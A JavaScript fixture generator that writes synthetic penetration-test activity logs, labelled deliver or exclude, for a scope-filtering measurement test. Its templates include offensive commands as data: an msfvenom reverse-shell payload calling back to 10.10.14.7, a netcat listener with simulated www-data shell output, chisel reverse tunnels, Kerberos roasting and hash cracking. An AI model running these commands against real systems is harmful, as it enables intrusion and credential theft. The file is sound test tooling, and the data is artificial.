// Spec 077 T030 — the synthetic "engagement A" sample for the question-count
// measurement (SC-003, plan D15). Deterministic: run it twice, get the same
// bytes. Writes, next to itself:
//   engagement-a.ndjson       day 1, exactly 2,000 lines
//   engagement-a-day2.ndjson  day 2, exactly 500 lines
//   engagement-a.scope.json   the scope both days are judged against
//
//   node test/fixtures/delivery/generate-engagement-a.mjs
//
// The composition below is what the measurement measures. It is not tuned to a
// threshold. Every line carries `_label` (deliver | exclude): what the operator
// would say about that row, which the test uses to play the operator.
import fs from 'node:fs'
import path from 'node:path'
import { fileURLToPath } from 'node:url'

const HERE = path.dirname(fileURLToPath(import.meta.url))

// ---- PRNG: mulberry32, one for the whole run (day 1 is drawn before day 2) ----
let state = 20261204 >>> 0
function rand() {
  state = (state + 0x6d2b79f5) >>> 0
  let t = state
  t = Math.imul(t ^ (t >>> 15), t | 1)
  t ^= t + Math.imul(t ^ (t >>> 7), t | 61)
  return ((t ^ (t >>> 14)) >>> 0) / 4294967296
}
const int = (lo, hi) => lo + Math.floor(rand() * (hi - lo + 1))
const pick = (list) => list[Math.floor(rand() * list.length)]
function shuffle(list) {
  for (let i = list.length - 1; i > 0; i--) {
    const j = Math.floor(rand() * (i + 1))
    ;[list[i], list[j]] = [list[j], list[i]]
  }
  return list
}

// ---- templates ----
const P1 = [
  ['nmap -sC -sV -p- {ip}', 'PORT    STATE SERVICE\n80/tcp  open  http\n445/tcp open  microsoft-ds'],
  ['nmap -sU --top-ports 50 {ip}', '53/udp open  domain'],
  ['curl -sk https://{name}/', '<title>Intranet</title>'],
  ['curl -s http://{ip}:8080/api/health', '{"status":"ok"}'],
  ['gobuster dir -u http://{name}/ -w /usr/share/wordlists/dirb/common.txt', '/admin (Status: 302)'],
  ['ffuf -u http://{name}/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt', 'backup [Status: 200]'],
  ['ssh svc_web@{ip}', ''],
  ['impacket-GetNPUsers megacorp.htb/ -dc-ip {ip} -usersfile users.txt -no-pass', "[-] User alice doesn't have UF_DONT_REQUIRE_PREAUTH set"],
  ['crackmapexec smb {ip} --shares', 'SMB  {ip}  445  DC01  [*] Windows Server 2019'],
  ['smbclient -L //{ip}/ -N', 'Sharename  Type\nIPC$       IPC'],
  ['dig axfr megacorp.htb @{ip}', '; Transfer failed.'],
  ['evil-winrm -i {ip} -u svc_web', '*Evil-WinRM* PS C:\\Users\\svc_web\\Documents>']
]
const P2 = [
  ['hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt', 'Status...........: Running'],
  ['john --wordlist=/usr/share/wordlists/rockyou.txt asrep.txt', '0g 0:00:00:05 DONE'],
  ['searchsploit apache 2.4.49', 'Apache HTTP Server 2.4.49 - Path Traversal'],
  ['python3 -m http.server 8000', 'Serving HTTP on port 8000'],
  ['python3 exploit.py', '[+] done'],
  ['vim exploit.py', ''],
  ['cat loot/users.txt', 'alice\nbob\nsvc_web'],
  ['chmod +x linpeas.sh', ''],
  ['gcc -o pwn pwn.c', ''],
  ['chisel server -p 8000 --reverse', 'server: Listening on port 8000']
]
const P2B = [['responder -I tun0', '[+] Listening for events...']]
const P3 = [
  ['msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.7 LPORT=4444 -f exe -o rev.exe', 'Saved as: rev.exe'],
  ['chisel client 10.10.14.7:8000 R:socks', 'client: Connected'],
  ['proxychains nmap -sT -p 445 172.16.5.10', '445/tcp open  microsoft-ds'],
  ['proxychains crackmapexec smb 172.16.5.0/24', 'SMB  172.16.5.10  445  FS02']
]
const P4 = [
  'cd ~/engagements/megacorp', 'cd ..', 'cd loot', 'ls', 'ls -la', 'clear', 'vim ~/notes/todo.md',
  'cat ~/notes/todo.md', 'brew update', 'brew upgrade', 'git -C ~/tools/PEASS-ng pull', 'code ~/notes',
  'python3 ~/scripts/rename_photos.py', 'top -l 1', 'history'
]
const P5 = ['github.com', 'raw.githubusercontent.com', 'pypi.org', 'files.pythonhosted.org', 'api.anthropic.com']
const P6 = [
  ['www.youtube.com', 'i.ytimg.com', 'rr3---sn-a5mekn7l.googlevideo.com'],
  ['www.reddit.com', 'www.redditstatic.com'],
  ['news.ycombinator.com'],
  ['mail.google.com', 'ssl.gstatic.com'],
  ['stackoverflow.com', 'cdn.sstatic.net'],
  ['www.exploit-db.com'],
  ['book.hacktricks.xyz'],
  ['en.wikipedia.org', 'upload.wikimedia.org'],
  ['www.bbc.co.uk', 'static.files.bbci.co.uk']
]
const SESSION_LINES = [
  '$ id\r\nuid=33(www-data) gid=33(www-data) groups=33(www-data)\r\n',
  '$ uname -a\r\nLinux web01 5.15.0-91-generic x86_64 GNU/Linux\r\n',
  '$ sudo -l\r\n(root) NOPASSWD: /usr/bin/find\r\n',
  '$ ls /home\r\nadmin  svc_web\r\n'
]
const PATHS = ['/', '/login', '/admin', '/api/users', '/static/app.js', '/backup.zip']
const STATUSES = [200, 302, 403, 404]
const WORK_QR = [
  ['enumerate the web host', 'Running a scan.'],
  ['check the SMB shares', 'Listing shares.'],
  ['look for kerberoastable users', 'Querying the DC.']
]
const OTHER_QR = [
  ['draft a birthday message for my sister', 'Here is a draft.'],
  ['suggest a dinner recipe with leftover rice', 'Try fried rice.']
]
const SCOPE = { targets: ['10.10.11.0/24', '*.megacorp.htb'], excludeTargets: [] }
const CWD = '/home/op/engagements/megacorp'
const TERMINALS = ['term-1', 'term-2', 'term-3']

// ---- the two days ----
const DAYS = [
  {
    day: 1, size: 2000, start: Date.UTC(2026, 0, 5, 9, 0, 0),
    ips: ['10.10.11.5', '10.10.11.20', '10.10.11.31'],
    names: ['dc01.megacorp.htb', 'intranet.megacorp.htb', 'mail.megacorp.htb'],
    counts: { p1: 260, http: 230, p7: 60, rev: 3, p2: 70, p2b: 0, p3: 15, p4: 160, w1: 8, w2: 6, w3: 0, o1: 4, o2: 1, p5: 30, p6: 25 }
  },
  {
    day: 2, size: 500, start: Date.UTC(2026, 0, 6, 9, 0, 0),
    ips: ['10.10.11.5', '10.10.11.20', '10.10.11.31', '10.10.11.40'],
    names: ['dc01.megacorp.htb', 'intranet.megacorp.htb', 'mail.megacorp.htb', 'files.megacorp.htb'],
    counts: { p1: 50, http: 55, p7: 15, rev: 1, p2: 18, p2b: 4, p3: 4, p4: 40, w1: 0, w2: 0, w3: 6, o1: 0, o2: 0, p5: 8, p6: 8 }
  }
]

function buildDay(spec) {
  const { day, size, start, ips, names, counts } = spec
  const lines = []
  let clock = start
  const n = { cmd: 0, flow: 0, tool: 0 }
  let firstItem = true
  let workTurn = 0
  let otherTurn = 0
  let workCmd = 0
  let sessions = 0

  const fill = (text, ip, name) => text.replaceAll('{ip}', ip ?? '').replaceAll('{name}', name ?? '')
  const hostsFor = (template) => ({
    ip: template.includes('{ip}') ? pick(ips) : null,
    name: template.includes('{name}') ? pick(names) : null
  })

  /** Advance the clock: `gap` first (an episode's own spacing), then emit. */
  const emit = (inEpisode, row, label) => {
    clock += firstItem ? 0 : inEpisode ? int(1000, 4000) : int(20000, 90000)
    firstItem = false
    const line = { ts: clock, agent_type: row.agent_type }
    if (row.target_id) line.target_id = row.target_id
    line.data = row.data
    line._label = label
    lines.push(line)
  }
  /** An episode's items, in order; the first one is spaced from the last episode. */
  const episode = (items, label) => {
    items.forEach((row, i) => emit(i > 0, row, typeof label === 'function' ? label(row, i) : label))
  }

  const shellRow = (sub, command, id, term, extra) => ({
    agent_type: 'shell',
    data: { subtype: sub, command, command_id: id, terminalId: term, cwd: CWD, shell: 'zsh', ...extra }
  })
  const shellEpisode = (command, output) => {
    const id = `c-${day}-${++n.cmd}`
    const term = pick(TERMINALS)
    const d = int(1, 30)
    return [
      shellRow('command_start', command, id, term),
      shellRow('command_end', command, id, term, { exit_code: 0, duration_sec: d, ...(output === '' ? {} : { stdout: output }) })
    ]
  }
  const httpEpisode = (host, p, status) => {
    const flow = `f-${day}-${++n.flow}`
    const url = `https://${host}${p}`
    return [
      { agent_type: 'scanner', target_id: host, data: { subtype: 'http_request_start', flow_id: flow, method: 'GET', url, host, port: 443 } },
      { agent_type: 'scanner', target_id: host, data: { subtype: 'http_response', flow_id: flow, status, url, host, content_length: int(0, 20000) } }
    ]
  }
  const dnsPair = (name, address) => {
    const flow = `f-${day}-${++n.flow}`
    return [
      { agent_type: 'dns', target_id: name, data: { subtype: 'dns_query', query_name: name, query_type: 'A', flow_id: flow, transport: 'udp' } },
      {
        agent_type: 'dns', target_id: name,
        data: { subtype: 'dns_response', query_name: name, query_type: 'A', response_code: 'NOERROR', answers: [{ name, type: 'A', ttl: 300, data: address }], flow_id: flow }
      }
    ]
  }
  const outsideAddress = () => `203.0.113.${int(1, 254)}`
  const aiRow = (provider, session, sub, extra) => ({ agent_type: 'agent', data: { subtype: sub, agent: provider, session_id: session, ...extra } })

  // Episode list: [kind, index within pool, extra]. The template of an episode
  // is its pool index mod the pool size, never random.
  const eps = []
  const add = (kind, count, extra) => { for (let i = 0; i < count; i++) eps.push({ kind, i, extra }) }
  add('p1', counts.p1)
  add('http', counts.http)
  add('p7', counts.p7)
  add('rev', counts.rev)
  add('p2', counts.p2)
  add('p2b', counts.p2b)
  add('p3', counts.p3)
  add('p4', counts.p4)
  add('work', counts.w1, { session: 's-work-1', provider: 'claude-code' })
  add('work', counts.w2, { session: 's-work-2', provider: 'codex' })
  add('work', counts.w3, { session: 's-work-3', provider: 'claude-code' })
  add('other', counts.o1, { session: 's-personal-1', provider: 'claude-code', label: 'exclude' })
  add('other', counts.o2, { session: 's-work-1', provider: 'claude-code', label: 'exclude' })
  add('p5', counts.p5)
  // Browsing sites. Day 1: round-robin over sites 1-7. Day 2: site 8, site 9,
  // then the rest round-robin over sites 1-9.
  for (let i = 0; i < counts.p6; i++) {
    const site = day === 1 ? i % 7 : i === 0 ? 7 : i === 1 ? 8 : (i - 2) % 9
    eps.push({ kind: 'p6', i, extra: { site } })
  }
  shuffle(eps)

  const exceed = () => { throw new Error(`day ${day}: episodes add up to more than ${size} items`) }

  for (const ep of eps) {
    switch (ep.kind) {
      case 'p1': {
        const [cmd, out] = P1[ep.i % P1.length]
        const { ip, name } = hostsFor(cmd + out)
        episode(shellEpisode(fill(cmd, ip, name), fill(out, ip, name)), 'deliver')
        break
      }
      case 'http': {
        const host = pick([...ips, ...names])
        episode(httpEpisode(host, pick(PATHS), pick(STATUSES)), 'deliver')
        break
      }
      case 'p7': {
        const name = pick(names)
        episode(dnsPair(name, '10.10.11.5'), 'deliver')
        break
      }
      case 'rev': {
        const id = `c-${day}-${++n.cmd}`
        const term = pick(TERMINALS)
        const sess = `sess-${day}-${++sessions}`
        const k = int(6, 12)
        const command = 'nc -lvnp 4444'
        const sx = { source: 'external-session', terminalId: sess, captured_by: 'redlog-session', command_id: id }
        const items = [
          shellRow('command_start', command, id, term),
          { agent_type: 'shell', data: { subtype: 'session_start', command, ...sx, segmentBytes: 65536, stdout_stderr: 'merged' } }
        ]
        for (let j = 0; j < k; j++) {
          const text = SESSION_LINES[j % SESSION_LINES.length]
          items.push({ agent_type: 'shell', data: { subtype: 'session_output', stdout: text, sequence: j, bytes: text.length, ...sx } })
        }
        items.push({ agent_type: 'shell', data: { subtype: 'session_end', exitCode: 0, ...sx } })
        items.push(shellRow('command_end', command, id, term, { exit_code: 0, duration_sec: int(1, 30) }))
        episode(items, 'deliver')
        break
      }
      case 'p2': {
        const [cmd, out] = P2[ep.i % P2.length]
        episode(shellEpisode(cmd, out), 'deliver')
        break
      }
      case 'p2b': {
        const [cmd, out] = P2B[ep.i % P2B.length]
        episode(shellEpisode(cmd, out), 'deliver')
        break
      }
      case 'p3': {
        const [cmd, out] = P3[ep.i % P3.length]
        episode(shellEpisode(cmd, out), 'deliver')
        break
      }
      case 'p4': {
        episode(shellEpisode(P4[ep.i % P4.length], ''), 'exclude')
        break
      }
      case 'work': {
        const { session, provider } = ep.extra
        const [q, r] = WORK_QR[workTurn++ % WORK_QR.length]
        const [cmd, out] = P1[workCmd++ % P1.length]
        const { ip, name } = hostsFor(cmd + out)
        const tu = `tu-${day}-${++n.tool}`
        const command = fill(cmd, ip, name)
        episode([
          aiRow(provider, session, 'user_message', { preview: q }),
          aiRow(provider, session, 'assistant_message', { preview: r }),
          aiRow(provider, session, 'tool_call', { tool_name: 'Bash', tool_use_id: tu, tool_input: { command } }),
          aiRow(provider, session, 'tool_result', { tool_use_id: tu, tool_name: 'Bash', output_preview: fill(out, ip, name) })
        ], 'deliver')
        break
      }
      case 'other': {
        const { session, provider, label } = ep.extra
        const [q, r] = OTHER_QR[otherTurn++ % OTHER_QR.length]
        episode([
          aiRow(provider, session, 'user_message', { preview: q }),
          aiRow(provider, session, 'assistant_message', { preview: r })
        ], label)
        break
      }
      case 'p5': {
        episode(dnsPair(P5[ep.i % P5.length], outsideAddress()), 'exclude')
        break
      }
      case 'p6': {
        const site = P6[ep.extra.site]
        const items = []
        for (const name of site) items.push(...dnsPair(name, outsideAddress()))
        items.push(...httpEpisode(site[0], '/', 200))
        episode(items, 'exclude')
        break
      }
      default:
        throw new Error(`unknown episode kind ${ep.kind}`)
    }
  }

  if (lines.length > size) exceed()
  // Fill to the day's size with single in-scope dns_query items, each after a gap.
  while (lines.length < size) {
    const name = pick(names)
    const flow = `f-${day}-${++n.flow}`
    emit(false, { agent_type: 'dns', target_id: name, data: { subtype: 'dns_query', query_name: name, query_type: 'A', flow_id: flow, transport: 'udp' } }, 'deliver')
  }
  return lines
}

const out = DAYS.map(buildDay)
const write = (file, lines) => fs.writeFileSync(path.join(HERE, file), lines.map((l) => JSON.stringify(l)).join('\n') + '\n')
write('engagement-a.ndjson', out[0])
write('engagement-a-day2.ndjson', out[1])
fs.writeFileSync(path.join(HERE, 'engagement-a.scope.json'), JSON.stringify(SCOPE, null, 2) + '\n')
console.log(`engagement-a.ndjson ${out[0].length} lines`)
console.log(`engagement-a-day2.ndjson ${out[1].length} lines`)
